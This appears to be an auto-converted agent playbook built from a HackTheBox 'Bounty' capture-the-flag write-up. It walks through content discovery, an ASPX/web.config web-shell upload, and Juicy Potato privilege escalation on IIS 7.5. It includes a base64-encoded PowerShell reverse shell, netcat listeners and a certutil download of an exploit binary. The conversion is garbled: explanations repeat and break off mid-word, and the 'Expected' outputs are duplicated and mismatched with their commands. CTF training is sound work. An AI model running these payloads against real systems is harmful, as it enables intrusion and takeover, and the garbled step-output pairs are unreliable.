---
id: challenge-bounty-3185aa
name: Bounty
description: Welcome to my another writeup! In this HackTheBox Bounty machine, you'll learn: Content discovery via gobuster, exploiting file upload vulnerbility & extension filter bypass, privilege escalation via abusing SeImpersonatePrivilege with Juicy Potato, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [bounty, file_upload, unknown]
tools: [nmap, gobuster, curl, netcat, python, file, radare2]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-b9c62be8f9cb
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Bounty

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-b9c62be8f9cb.json` (`TECH-5B26642DE91D8FFF`)
**Source validation:** `imported`

## When to use

- Bounty
- file_upload
- Unknown

## Steps

### 1. Service Enumeration

Create 2 environment variables for future use: As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP port scan: According to rustscan and nmap result, the target machine has 1 port is opened:

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:28:26(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:28:29(HKT)]
└> export LHOST=`ifconfig tun0 | grep -E 'inet [0-9]+\.[0-9]+\.[0-9]+\.[0-9]' | cut -d' ' -f10`
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:28:38(HKT)] └> mkdir scanning; rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -Pn -oN scanning/rustscan.txt [...] Open {target_ip}:80 [...] PORT STATE SERVICE REASON VERSION 80/tcp open http syn-ack Microsoft IIS httpd 7.5 |_http-title: Bounty | http-methods: | Supported Methods: OPTIONS TRACE GET HEAD POST |_ Potentially risky methods: TRACE |_http-server-header: Microsoft-IIS/7.5 Service Info: OS: Windows; 

### 2. HTTP on TCP port 80

Adding a new host to /etc/hosts: Home page: Nothing weird. It just render a static image. Now, we can perform content discovery using tools like gobuster to find hidden directories and files: Found file: /Transfer.aspx Found directory: /uploadedfiles In here, looks like we can upload some files.

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:29:21(HKT)]
└> echo "$RHOSTS bounty.htb" | sudo tee -a /etc/hosts
{target_ip} bounty.htb
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:30:54(HKT)] └> gobuster dir -u http://bounty.htb/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 40 [...] /. (Status: 200) [Size: 630] /iisstart.htm (Status: 200) [Size: 630] /Transfer.aspx (Status: 200) [Size: 941] [...] ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:34:53(HKT)] └> gobuster dir -u http://bounty.htb/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40 [...] 

### 3. Initial Foothold

Whenever I deal with an upload functionality, I always look for file upload vulnerability. If it doesn't have any or weak validation on the uploaded file, we can upload arbitrary files, including files that can execute arbitrary code! In the nmap's script scan (-sC) result, we knew that the web server is using "Microsoft IIS". Also, based on the file extension of file Transfer.aspx, the web application is written in ASP.NET framework. That being said,we can try to upload an ASPX (ASP.NET) webshe

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:33:20(HKT)]
└> cp /usr/share/webshells/aspx/cmdasp.aspx .
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:44:48(HKT)] └> curl http://bounty.htb/uploadedFiles/web.config --get --data-urlencode "cmd=whoami" [...] bounty\merlin ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:46:11(HKT)] └> rlwrap -cAr nc -lvnp 443 listening on [any] 443 ... connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 49157 PS C:\windows\system32\inetsrv> whoami; ipconfig /all bounty\merlin Windows IP Configuration Host Name . . . . . . . . . . . . :

### 4. Initial Foothold (command 2)

Whenever I deal with an upload functionality, I always look for file upload vulnerability. If it doesn't have any or weak validation on the uploaded file, we can upload arbitrary files, including files that can execute arbitrary code! In the nmap's script scan (-sC) result, we knew that the web server is using "Microsoft IIS". Also, based on the file extension of file Transfer.aspx, the web application is written in ASP.NET framework. That being said,we can try to upload an ASPX (ASP.NET) webshe

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:46:11(HKT)]
└> rlwrap -cAr nc -lvnp 443
listening on [any] 443 ...
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:44:48(HKT)] └> curl http://bounty.htb/uploadedFiles/web.config --get --data-urlencode "cmd=whoami" [...] bounty\merlin ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:46:11(HKT)] └> rlwrap -cAr nc -lvnp 443 listening on [any] 443 ... connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 49157 PS C:\windows\system32\inetsrv> whoami; ipconfig /all bounty\merlin Windows IP Configuration Host Name . . . . . . . . . . . . :

### 5. Initial Foothold (command 3)

Whenever I deal with an upload functionality, I always look for file upload vulnerability. If it doesn't have any or weak validation on the uploaded file, we can upload arbitrary files, including files that can execute arbitrary code! In the nmap's script scan (-sC) result, we knew that the web server is using "Microsoft IIS". Also, based on the file extension of file Transfer.aspx, the web application is written in ASP.NET framework. That being said,we can try to upload an ASPX (ASP.NET) webshe

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:46:31(HKT)]
└> curl http://bounty.htb/uploadedFiles/web.config --get --data-urlencode "cmd=powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA0AC4AMQA5ACIALAA0ADQAMwApADsAJABzAHQAcgBlAGEAbQAgAD0AIAAkAGMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsAWwBiAHkAdABlAFsAXQBdACQAYgB5AHQAZQBzACAAPQAgADAALgAuADYANQA1ADMANQB8ACUAewAwAH0AOwB3AGgAaQBsAGUAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApAHsAOwAkAGQAYQB0AGEAIAA9ACAAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAALQBUAHkAcABlAE4AYQBtAGUAIABTAHkAcwB0AGUAbQAuAFQAZQB4AHQALgBBAFMAQwBJAEkARQBuAGMAbwBkAGkAbgBnACkALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgB5AHQAZQBzACwAMAAsACAAJABpACkAOwAkAHMAZQBuAGQAYgBhAGMAawAgAD0AIAAoAGkAZQB4ACAAJABkAGEAdABhACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACAAKQA7ACQAcwBlAG4AZABiAGEAYwBrADIAIAA9ACAAJABzAGUAbgBkAGIAYQBjAGsAIAArACAAIgBQAFMAIAAiACAAKwAgACgAcAB3AGQAKQAuAFAAYQB0AGgAIAArACAAIgA+ACAAIgA7ACQAcwBlAG4AZABiAHkAdABlACAAPQAgACgAWwB0AGUAeAB0AC4AZQBuAGMAbwBkAGkAbgBnAF0AOgA6AEEAUwBDAEkASQApAC4ARwBlAHQAQgB5AHQAZQBzACgAJABzAGUAbgBkAGIAYQBjAGsAMgApADsAJABzAHQAcgBlAGEAbQAuAFcAcgBpAHQAZQAoACQAcwBlAG4AZABiAHkAdABlACwAMAAsACQAcwBlAG4AZABiAHkAdABlAC4ATABlAG4AZwB0AGgAKQA7ACQAcwB0AHIAZQBhAG0ALgBGAGwAdQBzAGgAKAApAH0AOwAkAGMAbABpAGUAbgB0AC4AQwBsAG8AcwBlACgAKQA="
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:44:48(HKT)] └> curl http://bounty.htb/uploadedFiles/web.config --get --data-urlencode "cmd=whoami" [...] bounty\merlin ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:46:11(HKT)] └> rlwrap -cAr nc -lvnp 443 listening on [any] 443 ... connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 49157 PS C:\windows\system32\inetsrv> whoami; ipconfig /all bounty\merlin Windows IP Configuration Host Name . . . . . . . . . . . . :

### 6. merlin to NT AUTHORITY\\SYSTEM

After gaining initial foothold on the target machine, we need to escalate our privilege. To do so, we need to enumerate the system. Check our current user's privilege: Hmm... This user has SeImpersonatePrivilege. SeImpersonatePrivilege means that this privilege allows the account to impersonate other accounts, so long as they have authenticated. Whenever a user authenticates to a host, a token (logon sessions inside the LSASS process) resides on the system until the next restart. (From https://j

```bash
PS C:\windows\system32\inetsrv> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

**Expected:** PS C:\windows\system32\inetsrv> net user [...] ------------------------------------------------------------------------------- Administrator Guest merlin ... PS C:\windows\system32\inetsrv> systeminfo [...] OS Name: Microsoft Windows Server 2008 R2 Datacenter OS Version: 6.1.7600 N/A Build 7600 [...] System Type: x64-based PC [...] ... PS C:\windows\system32\inetsrv> certutil -urlcache -split -f http://{target_ip}/JuicyPotato.exe C:\windows\Temp\JuicyPotato.exe [...] CertUtil: -URLCache command 

### 7. merlin to NT AUTHORITY\\SYSTEM (command 2)

After gaining initial foothold on the target machine, we need to escalate our privilege. To do so, we need to enumerate the system. Check our current user's privilege: Hmm... This user has SeImpersonatePrivilege. SeImpersonatePrivilege means that this privilege allows the account to impersonate other accounts, so long as they have authenticated. Whenever a user authenticates to a host, a token (logon sessions inside the LSASS process) resides on the system until the next restart. (From https://j

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:52:19(HKT)]
└> file /opt/juicy-potato/JuicyPotato.exe
/opt/juicy-potato/JuicyPotato.exe: PE32+ executable (console) x86-64, for MS Windows, 7 sections
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:52:26(HKT)]
└> python3 -m http.server -d /opt/juicy-potato 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** PS C:\windows\system32\inetsrv> net user [...] ------------------------------------------------------------------------------- Administrator Guest merlin ... PS C:\windows\system32\inetsrv> systeminfo [...] OS Name: Microsoft Windows Server 2008 R2 Datacenter OS Version: 6.1.7600 N/A Build 7600 [...] System Type: x64-based PC [...] ... PS C:\windows\system32\inetsrv> certutil -urlcache -split -f http://{target_ip}/JuicyPotato.exe C:\windows\Temp\JuicyPotato.exe [...] CertUtil: -URLCache command 

### 8. merlin to NT AUTHORITY\\SYSTEM (command 3)

After gaining initial foothold on the target machine, we need to escalate our privilege. To do so, we need to enumerate the system. Check our current user's privilege: Hmm... This user has SeImpersonatePrivilege. SeImpersonatePrivilege means that this privilege allows the account to impersonate other accounts, so long as they have authenticated. Whenever a user authenticates to a host, a token (logon sessions inside the LSASS process) resides on the system until the next restart. (From https://j

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bounty)-[2023.08.14|14:55:36(HKT)]
└> rlwrap -cAr nc -lvnp 53
listening on [any] 53 ...
```

**Expected:** PS C:\windows\system32\inetsrv> net user [...] ------------------------------------------------------------------------------- Administrator Guest merlin ... PS C:\windows\system32\inetsrv> systeminfo [...] OS Name: Microsoft Windows Server 2008 R2 Datacenter OS Version: 6.1.7600 N/A Build 7600 [...] System Type: x64-based PC [...] ... PS C:\windows\system32\inetsrv> certutil -urlcache -split -f http://{target_ip}/JuicyPotato.exe C:\windows\Temp\JuicyPotato.exe [...] CertUtil: -URLCache command 

### 9. Rooted

root.txt:

**Expected:** PS C:\Users\Administrator\Desktop> type root.txt {Redacted}

## Placeholders to review

`HKT`, `RHOSTS`, `LHOST`, `PRIVILEGES`, `INFORMATION`, `PE32`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
